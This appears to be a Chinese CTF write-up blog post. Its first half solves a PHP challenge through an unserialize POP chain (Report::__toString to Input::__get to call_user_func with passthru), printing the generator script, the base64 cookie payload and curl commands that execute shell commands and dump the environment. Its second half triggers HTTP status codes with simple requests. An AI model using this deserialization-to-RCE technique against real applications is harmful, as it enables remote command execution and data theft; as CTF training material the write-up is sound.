---
title: CTF题解
date: 2026-12-15 15:58:00
tags:
  - CTF
description: 拼尽全力也无法战胜吗？
cover: /images/covers/cover-1797323098683.webp
---

#### **safe_php**



拿到这个题目，不知道要干嘛，但是吧，手上有一个题目给的

`source.rar`先解压看看



在`migate.php`里看到

```
$state = false;
if (isset($_COOKIE['init_state'])) {
    $state = unserialize(base64_decode($_COOKIE['init_state']));
}
```

那是很好了，看起来很像php对象注入的入口了，居然敢这样读cookie,下一步就是要找有哪些魔术方法，和魔术方法里有什么可以利用的危险函数



`lnput.php`

```
 public function __get($key)
    {
        return $this->fetch($key);
    }
```

`Report.php`

```
 public function __toString()
    {
        $out = $this->title . "\n";
        foreach ($this->rows as $row) {
            $out .= $row['id'] . ',' . $row['name'] . ',' . $row['owner']->nickname . "\n";
        }
```

`Settings.php`

```
public function __toString()
    {
        return serialize($this->data);
    }
```



但是呢，魔术方法是有了，那该去哪里触发有是大问题

看个好东西

`Driver.php`

```
public function __construct($driverName, $prefix = 'lab_')
    {
        $this->driverName = $driverName;
        $this->prefix = $prefix;

        $class = 'Adapter_' . $driverName; 
        try {
            $this->instance = new $class();
        } catch (Throwable $e) {
            exit('不支持的存储驱动。');
        }
    }
}
```

 `$class = 'Adapter_' . $driverName;`这一句看起来平平无奇，但是如果这个`$driverName`是对象呢，那是不是就可以触发

魔术方法`__toString()`了

再然后呢在`lnput.php`可以看到`call_user_func($fn, $value);`

并且`$fn` 来自 $this->filters、$value 来自 $this->data，两个参数都是对象属性，反序列化时全由我决定 → 任意函数 + 任意单参数

他应该可以成为sink

所以目标就是用它，如果可以用上，那想那到flag应该就没用什么问题了，刚刚前面的`__get($key)`可以让`__toString()`里面的`$row['owner']->nickname`触发，只需要`owner`是Input对象就可以了



所以先构建一下思路：

**入口拿到对象然后Driver 使用对象 接着Report 自动运行 ，Report 读取 Input 属性 触发Input的魔术方法取出数据，过滤器处理数据最后到达函数调用位置**



来尝试发cookie,但是发也是有讲究的，你要到反序列化那步才可以啊,这里有4道校验

门 1 锁文件  !isset($_GET['initialize']) && file_exists('config.inc.php')

门 2 来源   strpos(HTTP_REFERER, HTTP_HOST) === false

门 3 写态  `!empty($_POST)` → setcookie → exit

门 4 结构  !is_array($state) || !isset($state['driver'],$state['prefix'])



1. `?initialize=1` 破锁文件
2. `Referer `头破来源校验
3. 只发 GET 避开 `setcookie` 分支
4. 数组必须带 `driver` + `prefix` 两个键



上探针 payload

```
<?php
// probe.php 
echo base64_encode(serialize(array(
    'driver' => 'mysql',
    'prefix' => 'x',
))), "\n";
```

输出了

cookie:

```
YToyOntzOjY6ImRyaXZlciI7czo1OiJteXNxbCI7czo2OiJwcmVmaXgiO3M6MToieCI7fQ==
```

然后来PowerShell

```
curl.exe -i "http://134.175.144.66:30272/migrate.php?initialize=1" -H "Referer: http://134.175.144.66:30272/" -H "Cookie: init_state=YToyOntzOjY6ImRyaXZlciI7czo1OiJteXNxbCI7czo2OiJwcmVmaXgiO3M6MToieCI7fQ=="
```

![image-20261207011324820](/images/posts/ADCTF2026safe_php/image-20261207011324820.png)

返回 `不支持的存储驱动。` —— 既没回「已完成初始化」也没回第 1 步表单，说明已穿过 `unserialize` 与门 4，进入 `new Driver()` 后才失败，那就是这个入口真的可以用嘛



然后写正式的payload (gen.php)

```
<?php
/** LabMS POP 链生成器：类定义照抄目标源码，仅保留结构 */
class Input {
    private $data = array();
    private $filters = array();
    public function __get($key) { return $this->fetch($key); }
    public function fetch($key, $default = null) {
        $value = isset($this->data[$key]) ? $this->data[$key] : $default;
        if (is_array($value) || strlen($value) == 0) { $value = $default; }
        return $this->useFilters($value);
    }
    private function useFilters($value) {
        if (!empty($this->filters)) {
            foreach ($this->filters as $fn) {
                $value = is_array($value)
                    ? array_map($fn, $value)
                    : call_user_func($fn, $value);   // sink
            }
            $this->filters = array();
        }
        return $value;
    }
}
class Report {
    private $title; private $rows = array();
    public function __toString() {
        $out = $this->title . "\n";
        foreach ($this->rows as $row) {
            $out .= $row['id'] . ',' . $row['name'] . ','
               . $row['owner']->nickname . "\n";  // 触发 __get
        }
        return $out;
    }
}
// 反射写 private，避免手拼 \0Class\0prop 出错
function set($obj, $prop, $val) {
    $r = new ReflectionProperty(get_class($obj), $prop);
    $r->setAccessible(true); $r->setValue($obj, $val);
}

$input = new Input();
set($input, 'data',    array('nickname' => 'ls -la /; echo ---; ls -la /var/www/html; echo ---; env'));
set($input, 'filters', array('passthru'));        // 必须带输出副作用

$report = new Report();
set($report, 'title', 't');
set($report, 'rows',  array(array('id'=>1, 'name'=>'n', 'owner'=>$input)));

// 外层结构保持 array+driver+prefix；对象放 driver 位
echo base64_encode(serialize(array(
    'driver' => $report,
    'prefix' => 'x',
))), "\n";
```

我是用kali跑的，所以不一定完全适配

![image-20261207011754334](/images/posts/ADCTF2026safe_php/image-20261207011754334.png)

反序列化后的结构是

```
a:2:{s:6:"driver";O:6:"Report":2:{
  s:13:"\0Report\0title"; s:1:"t";
  s:12:"\0Report\0rows"; a:1:{i:0;a:3:{
      s:2:"id";i:1; s:4:"name";s:1:"n";
      s:5:"owner";O:5:"Input":2:{
          s:11:"\0Input\0data";    a:1:{s:8:"nickname";s:55:"ls -la /; ...; env";}
          s:14:"\0Input\0filters"; a:1:{i:0;s:8:"passthru";}}}}}
  s:6:"prefix";s:1:"x";}
```



然后利用powershell

```
curl.exe -i "http://134.175.144.66:31788/migrate.php?initialize=1" ^
  -H "Referer: http://134.175.144.66:31788/" `
  -H "Cookie: init_state=YToyOntzOjY6ImRyaXZlciI7Tzo2OiJSZXBvcnQiOjI6e3M6MTM6IgBSZXBvcnQAdGl0bGUiO3M6MToidCI7czoxMjoiAFJlcG9ydAByb3dzIjthOjE6e2k6MDthOjM6e3M6MjoiaWQiO2k6MTtzOjQ6Im5hbWUiO3M6MToibiI7czo1OiJvd25lciI7Tzo1OiJJbnB1dCI6Mjp7czoxMToiAElucHV0AGRhdGEiO2E6MTp7czo4OiJuaWNrbmFtZSI7czo1NToibHMgLWxhIC87IGVjaG8gLS0tOyBscyAtbGEgL3Zhci93d3cvaHRtbDsgZWNobyAtLS07IGVudiI7fXM6MTQ6IgBJbnB1dABmaWx0ZXJzIjthOjE6e2k6MDtzOjg6InBhc3N0aHJ1Ijt9fX19fXM6NjoicHJlZml4IjtzOjE6IngiO30="
```



因为我们的sink`call_user_func($fn, $value)`可以跑命令和函数,但不一定马上就用对命令，所以需要过一便把flag试出来

返回是

```
HTTP/1.1 200 OK
Content-Length: 3020

total 80
drwxr-xr-x 1 root root 4096 Dec  5 10:37 .
...
-r--r--r--  1 root root   82 Dec  5 10:37 flag
...
---
PWD=/var/www/html
FLAG=flag{yOu_haVE_IEaRneD_H0W_TO-fInD-and-eXPloIT_A_pOp_CH@in-in-php-unserialization0}
不支持的存储驱动
```

所以

```
flag{yOu_haVE_IEaRneD_H0W_TO-fInD-and-eXPloIT_A_pOp_CH@in-in-php-unserialization0}
```

![image-20261207010846119](/images/posts/ADCTF2026safe_php/image-20261207010846119.png)

![image-20261207010900354](/images/posts/ADCTF2026safe_php/image-20261207010900354.png)

![image-20261207010912051](/images/posts/ADCTF2026safe_php/image-20261207010912051.png)

到这里就结束这道题











#### 张雪峰老师，我还记得你



101:协议切换

robots.txt 里明明白白列了 Disallow: /ws。/ws 这个路径名就是 WebSocket 的缩写暗示

所以我们直接协议切换到WebSocket就可以了，在请求头里加

`Upgrade：websocket`



200：OK

登录就送



201：资源创建成功。

上传一个图片就可以了



301和307 

301 是这个地址永久搬家了，以后都去新地址；307 是只是临时挪一下，下次还来这儿，两者语义差别是 301 允许浏览器把 POST 改成 GET 跳转，307 不允许

   robots.txt 泄露了/api/album 和 /api/trash

所以：

```
curl.exe -i http://134.175.144.66:31214/api/album //301
curl.exe -i http://134.175.144.66:31214/api/trash //307
```

响应里会带 `Location: /api/gallery`，告诉你跳去哪儿。**`-i` 必须加**，否则重定向那行头看不见

![image-20261207133121464](/images/posts/ADCTF2026safe_php/image-20261207133121464.png)

![image-20261207133246895](/images/posts/ADCTF2026safe_php/image-20261207133246895.png)



400:请求本身格式错、或者内容不合规

注意到这个上传图片是有大小限制的，我直接给他造个超大的

```
fsutil file createnew big.png 1100000
curl.exe -i -F "image=@big.png;filename=big.png;type=image/png" "http://134.175.144.66:30151/api/gallery"
```

![image-20261207133800165](/images/posts/ADCTF2026safe_php/image-20261207133800165.png)



401:需要身份认证

但是其实你只需要点击一下张老师的图片他直接就会出来，非常不错



403：服务器拒绝请求，应该就是权限不够

那就构造一个脚本

```
import requests

url = "http://134.175.144.66:30151/static/00_xuefeng.jpg"

headers = {
    "Authorization": "Bearer invalid"
}

r = requests.get(url, headers=headers, timeout=5)

print("Status:", r.status_code)
print("Headers:", dict(r.headers))
print("Body:", r.text)
```

![image-20261207134453986](/images/posts/ADCTF2026safe_php/image-20261207134453986.png)

关键在

```
headers = {
    "Authorization": "Bearer invalid"
}
```

构造请求头字典。`Authorization` 是标准的凭证头，`Bearer invalid` 的意思是"我带着一个 token，但这个 token 是瞎编的"

所以最后他认下了身份，但是这个身份没权限看张老师(这个我卡的挺久的所以比较详细)



404：资源不存在

那很简单了随便在`url`后面加点肯定没有的东西比如 `/122`啥的



405：请求方法不被服务器允许

那我直接用DELETE 试试就可以了啊

```
curl.exe -i -X DELETE http://134.175.144.66:30151/
```

![image-20261207135603643](/images/posts/ADCTF2026safe_php/image-20261207135603643.png)



409:请求跟服务器当前状态冲突

那我直接上传两个同名文件试试就可以了

把上传时的包抓住，第一次正常上传200，没问题，第二次包原封不动得再上传一次，直接冲突409了



411：服务器要求必须带上Content-Length请求头

我直接删了不就行了,curl会自动补上所以直接抓包

![image-20261207141215332](/images/posts/ADCTF2026safe_php/image-20261207141215332.png)

把这个删了

![image-20261207141413992](/images/posts/ADCTF2026safe_php/image-20261207141413992.png)

注意记得把设置关了，不然会自动补上



412：请求前提不成立

最常见的是 `If-Match`——"只有当资源版本是 X 时才执行"，那随便编个不存在的版本号就能触发

```
curl.exe  -i -H 'If-Match: "x"'http://134.175.144.66:30837/
```



![image-20261207141906932](/images/posts/ADCTF2026safe_php/image-20261207141906932.png)



414：URL太长

造一个几千字符的路径就行

```
$H = "http://134.175.144.66:30837"
$u = "$H/" + ('A' * 9000)
curl.exe -i -o NUL -w "%{http_code}`n" "$u"
```

![image-20261207142338954](/images/posts/ADCTF2026safe_php/image-20261207142338954.png)



415:服务器不支持请求体里的类型

服务端只收图片，那就传个文本文件、但**把文件名伪装成图片**。这样后缀检查过了、内容检查挂了

```
curl.exe  -i -F "image=@t.txt;filename=t.png;type=text/plain" http://134.175.144.66:30837/api/gallery
```

![image-20261207142711297](/images/posts/ADCTF2026safe_php/image-20261207142711297.png)



418:1998 年愚人节 RFC 搞出来的彩蛋状态码，意思是「我是茶壶，泡不了咖啡」。这类码不会自然出现，必须服务端**专门写了个分支**才回得出来

`/api/teapot` 这个路径就是 robots.txt 泄露的三个之一。服务端见到这个路径直接硬编码返回 {"msg":"I'm a teapot, not for coffee."}，所以不用带任何参数

```
curl -i http://134.175.144.66:30837/api/teapot
```

![image-20261207143018339](/images/posts/ADCTF2026safe_php/image-20261207143018339.png)



503:服务暂时不可用

把图片传满，再上传一个新得图

```
for ($i=1; $i -le 10; $i++) {
  curl.exe -s -F "image=@t.txt;filename=p$i.png;type=image/png" "http://134.175.144.66:30837/api/gallery" | Out-Null
}
curl.exe -i -F "image=@t.txt;filename=over.png;type=image/png" "http://134.175.144.66:30837/api/gallery"
```



![image-20261207143321124](/images/posts/ADCTF2026safe_php/image-20261207143321124.png)



505:服务器不支持请求的HTTP版本

直接把HTTP1.1改成HTTP9.9

```
$tcp = New-Object System.Net.Sockets.TcpClient("134.175.144.66", 30837)
$st  = $tcp.GetStream()
$w   = New-Object System.IO.StreamWriter($st); $w.NewLine = "`r`n"
$w.WriteLine("GET / HTTP/9.9")
$w.WriteLine("Host: 134.175.144.66:30837")
$w.WriteLine()
$w.Flush()
(New-Object System.IO.StreamReader($st)).ReadLine()
$tcp.Close()
```

![image-20261207143713761](/images/posts/ADCTF2026safe_php/image-20261207143713761.png)



到此为止张老师也结束了

![be75f608366ccd3acd568064e149c0ea](/images/posts/ADCTF2026safe_php/be75f608366ccd3acd568064e149c0ea.png)

![2ea954ef67f5efbdf1cc10312d77b7e1](/images/posts/ADCTF2026safe_php/2ea954ef67f5efbdf1cc10312d77b7e1.png)

![03c95adf7418822dd17556a75b9b60b9](/images/posts/ADCTF2026safe_php/03c95adf7418822dd17556a75b9b60b9.png)

拼出来就是flag
